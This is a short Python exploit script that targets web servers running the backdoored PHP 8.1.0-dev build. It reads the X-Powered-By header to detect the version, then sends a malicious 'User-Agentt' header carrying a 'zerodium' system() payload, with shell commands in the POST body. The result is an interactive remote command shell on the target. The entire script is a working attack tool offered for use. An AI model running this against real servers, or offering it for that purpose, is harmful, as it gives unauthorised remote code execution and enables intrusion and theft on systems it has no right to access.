#!/usr/bin/env python3



import os
import time
import requests
from cmd import Cmd
import re
import sys


os.system("clear")

print("loading... made by Rebirth.xxx")

time.sleep(3)

if len(sys.argv) != 2:
    print("USE: python3 main.py <URL>")
    sys.exit()

url = sys.argv[1]

class Terminal(Cmd):
    prompt = "$ > "
    def default(self, args):
        exploiter(args)

def check_version():
    global url
    print("Loading exploit \n[+] Author: @linuxforums\n")
    print("Checking PHP version")
    version = requests.get(url)
    version = version.headers
    php_version = version['X-Powered-By']
    print(f"PHP version is {php_version}\n")
    if "8.1.0-dev" in php_version:
        print("Trying to exploit\nrunning exploit\n")
    else:
        print("Dosent seem to work\ntrying to run anyway\n")
def exploiter(command):
    global url
    session = requests.session()
    header = {"User-Agentt" : "zerodiumvar_dump(system($_REQUEST['cmd']));"}
    data = {"cmd" : f"{command} 2>&1; echo 'end_of_command'"}
    output = session.post(url, data = data, headers = header)
    output = re.search("(.*?)end_of_command", output.text, re.DOTALL).group(1)
    print(output)
    if not output:
        print("Error")
if __name__ == ("__main__"):
    check_version()
    terminal = Terminal()
    terminal.cmdloop()
